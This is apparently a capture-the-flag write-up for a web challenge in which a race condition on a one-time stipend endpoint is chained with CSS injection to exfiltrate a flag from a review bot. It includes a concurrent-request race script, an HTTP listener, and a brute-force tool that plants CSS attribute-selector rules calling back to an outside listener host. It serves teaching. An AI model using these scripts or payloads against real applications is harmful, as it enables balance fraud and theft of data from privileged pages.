# Paradox

**Difficulty:** Hard | **Points:** 200 | **Category:** Web

---

## Overview

A marketplace application with no source code provided. The objective is to find and chain two vulnerabilities to retrieve the flag.

## Reconnaissance

After registering and logging in, we land on a dashboard for an "Internal Asset Exchange" — a marketplace where employees can requisition office assets using their account balance.

![Dashboard](screenshots/01-dashboard.png)

Key observations:
- **Balance: $0** — we start with nothing
- **Vendor status: Unverified** — there's some kind of verified tier
- **"Claim New-Hire Stipend"** — a one-time $10 bonus for new accounts
- Navigation: Exchange, List an Asset, Vendor Profile, Sign Out

Let's claim the stipend and explore the Exchange:

![Exchange page](screenshots/02-exchange.png)

Two items available:
- **Office Supplies Voucher** — $10 (useless)
- **Verified Vendor Status** — $500 (unlocks a customizable vendor profile page, "reviewed periodically by Procurement")

The gap between our $10 and the $500 target is the first puzzle. We can only claim the stipend once — the button changes to "New-hire stipend already claimed on this account." There's no way to earn more money through normal functionality.

## Vulnerability 1: Race Condition

### The thinking process

When an application gives you something "one time only," the question is: **how does it enforce that limit?** Typically:

1. Check if the user has already claimed → if yes, reject
2. Add $10 to the balance
3. Mark the stipend as claimed

If steps 1 and 2 aren't **atomic** (wrapped in a transaction or lock), there's a window where multiple requests can all pass the check before any of them mark it as claimed. That's a race condition — also called a Time-of-Check to Time-of-Use (TOCTOU) bug.

### Exploitation

The idea is simple: send dozens of claim requests simultaneously so they all hit the check before any single one finishes updating the "claimed" flag. We wrote a Python script that fires 100 concurrent requests:

```python
#!/usr/bin/env python3
import requests
import threading

TARGET = "http://TARGET_IP:PORT"
USERNAME = "player"
PASSWORD = "password123"

def login():
    s = requests.Session()
    s.post(f"{TARGET}/register.php", data={
        "username": USERNAME, "password": PASSWORD
    })
    s.post(f"{TARGET}/login.php", data={
        "username": USERNAME, "password": PASSWORD
    })
    return s

def claim(session, results, i):
    try:
        r = session.post(f"{TARGET}/claim-bonus.php")
        results[i] = r.status_code
    except Exception as e:
        results[i] = str(e)

def main():
    session = login()
    print("[*] Registered and logged in. Starting race...")

    threads = []
    results = {}
    for i in range(100):
        t = threading.Thread(target=claim, args=(session, results, i))
        threads.append(t)
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    success = sum(1 for v in results.values() if v == 200)
    print(f"[+] {success}/100 requests returned 200")

if __name__ == "__main__":
    main()
```

![Race script output](screenshots/03-race-script.png)

100/100 requests returned 200. Checking the dashboard:

![Balance after race](screenshots/04-race-result.png)

**Balance: $610.** Each successful race-won request added $10. We now have more than enough to buy Verified Vendor Status.

### Why this works

The claim endpoint follows a check-then-set pattern without proper locking:

```
Thread 1: has_claimed? → NO  → add $10 → set claimed=true
Thread 2: has_claimed? → NO  → add $10 → set claimed=true  (checks before Thread 1 sets the flag)
Thread 3: has_claimed? → NO  → add $10 → set claimed=true  (same window)
...
```

All 100 threads check the flag in the same instant. They all see "not claimed" because none of them has committed yet. Then they all add $10. The fix would be a database transaction with a row-level lock — but the developer didn't use one.

## Vulnerability 2: CSS Injection

### Discovering the attack surface

After buying Verified Vendor Status ($500), we unlock a **Vendor Profile** page with a "Custom Profile Stylesheet" field:

![Vendor Profile](screenshots/05-vendor-profile.png)

A text area where we can enter custom CSS, with a critical note at the bottom:

> "This stylesheet is applied to your profile wherever it is displayed in the internal vendor directory, **including during Procurement's periodic review.**"

This is the key. If the CSS only applied to our own view, it would be useless. But it's also rendered when **a bot ("Procurement") visits a review page**. If that review page contains sensitive data — like a flag — we can use CSS to exfiltrate it.

### Understanding CSS attribute-selector exfiltration

CSS can't execute JavaScript, but it can **conditionally load external resources** based on HTML attribute values. The `[attribute^="value"]` selector matches elements whose attribute **starts with** a specific string. Combined with `background: url(...)`, we can make the browser send a request to our server when a match is found.

For example, if the review page has:

```html
<input id="flag-value" value="RPCTF{r4c3_t0_c55}">
```

We can inject CSS rules like:

```css
input#flag-value[value^="RPCTF{a"] { background: url(http://LISTENER/leak?c=a); }
input#flag-value[value^="RPCTF{b"] { background: url(http://LISTENER/leak?c=b); }
input#flag-value[value^="RPCTF{c"] { background: url(http://LISTENER/leak?c=c); }
...
input#flag-value[value^="RPCTF{r"] { background: url(http://LISTENER/leak?c=r); }
```

When the bot's browser renders these rules, only the one matching the flag's actual value fires — loading `http://LISTENER/leak?c=r`. We catch that request and learn the next character is `r`. Then we update the CSS with `RPCTF{r` as the prefix and test the next character. Repeat until we hit the closing `}`.

### Finding the target element

We know the bot visits a review page. Directory enumeration on `/admin/` reveals `review.php` — it returns a 403 (admin only), but confirming it exists tells us where the bot goes. Since CSS can only exfiltrate from HTML **attributes** (not raw text), the flag is likely in an `input` element's `value` attribute.

We confirm by testing a generic rule: `input[value^="RPCTF"]` with a callback — and it fires. The flag is in `input#flag-value`.

### Building the exfiltration tool

The exploit requires two components:

**1. A listener** that logs incoming requests to a file:

```python
#!/usr/bin/env python3
import http.server
import datetime

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        line = f"{datetime.datetime.utcnow().isoformat()} {self.path}\n"
        with open("hits.log", "a") as f:
            f.write(line)
            f.flush()
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, fmt, *args):
        pass

if __name__ == "__main__":
    import sys
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 9999
    http.server.HTTPServer(("0.0.0.0", port), Handler).serve_forever()
```

**2. A brute-force script** that iterates through each character position, injects CSS rules for every candidate character, waits for the bot to visit, and reads which character matched from the listener's log:

```python
#!/usr/bin/env python3
import sys, time, urllib.parse, requests

CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789_}"
KNOWN_PREFIX = "RPCTF{"
POLL_INTERVAL = 2
BOT_CYCLE_WAIT = 18

def login(session, base_url, username, password):
    session.post(f"{base_url}/login.php",
                 data={"username": username, "password": password})

def rule_for(ch, prefix, listener):
    guess = prefix + ch
    tag = urllib.parse.quote(ch, safe="")
    return f'input[value^="{guess}"]{{background:url(http://{listener}/{len(prefix)}/{tag})}}'

def upload_css(session, base_url, prefix, listener, chars):
    css = "".join(rule_for(ch, prefix, listener) for ch in chars)
    session.post(f"{base_url}/vendor.php", data={"custom_css": css})

def wait_for_hit(hits_log, since, pos, timeout):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with open(hits_log) as f:
                lines = f.readlines()
        except FileNotFoundError:
            lines = []
        for line in lines[since:]:
            if f"/{pos}/" in line:
                tag = line.strip().rsplit("/", 1)[-1]
                return urllib.parse.unquote(tag), len(lines)
        time.sleep(POLL_INTERVAL)
    return None, since

def main():
    base_url, username, password, listener = sys.argv[1:5]
    open("hits.log", "w").close()

    session = requests.Session()
    login(session, base_url, username, password)
    print(f"[*] Logged in as {username}")

    prefix = KNOWN_PREFIX
    line_count = 0

    while not prefix.endswith("}"):
        pos = len(prefix)
        upload_css(session, base_url, prefix, listener, CHARSET)
        print(f"[*] Position {pos}: waiting for bot...")
        ch, line_count = wait_for_hit("hits.log", line_count, pos,
                                       BOT_CYCLE_WAIT + 10)
        if ch is None:
            print(f"[!] Timeout at position {pos}. Partial: {prefix}")
            break
        prefix += ch
        print(f"[+] Position {pos}: '{ch}'  ->  {prefix}")

    print(f"\n=== RESULT: {prefix} ===")

if __name__ == "__main__":
    main()
```

### Running the exploit

In one terminal, start the listener:

```bash
python3 listener.py 9999
```

In another, run the extraction:

```bash
python3 brute.py http://TARGET:PORT username password LISTENER_IP:9999
```

The bot visits the review page every ~15 seconds. Each cycle leaks one character. The extraction runs automatically:

![Flag extraction](screenshots/06-flag-exfil.png)

Each position is extracted in one bot cycle (~16 seconds). The full flag is revealed character by character.

## Flag

```
RPCTF{r4c3_t0_c55}
```

## Key Takeaways

- **Race conditions hide in "one-time" features.** Any time an application says "you can only do this once," ask yourself: what happens if I do it 100 times simultaneously? If the check and the action aren't atomic, the limit is bypassable.

- **CSS injection is a real exfiltration vector.** You don't need JavaScript to steal data from a page. CSS attribute selectors combined with `background: url()` can leak sensitive values character by character. The only requirement is that the data lives in an HTML attribute (like `value`, `data-*`, or `href`) and your CSS is rendered in the same context.

- **"Reviewed periodically" means there's a bot.** Whenever a web app mentions automated review, scheduled processing, or periodic checks, there's likely a headless browser visiting a page on a timer. That browser is your target — it renders your injected content in a privileged context.

- **Chain vulnerabilities to reach the goal.** Neither bug alone gives you the flag. The race condition gives you money. The money gives you the CSS injection surface. The CSS injection gives you the flag. This is how real-world exploitation works — single vulnerabilities are rarely enough; it's the chain that matters.
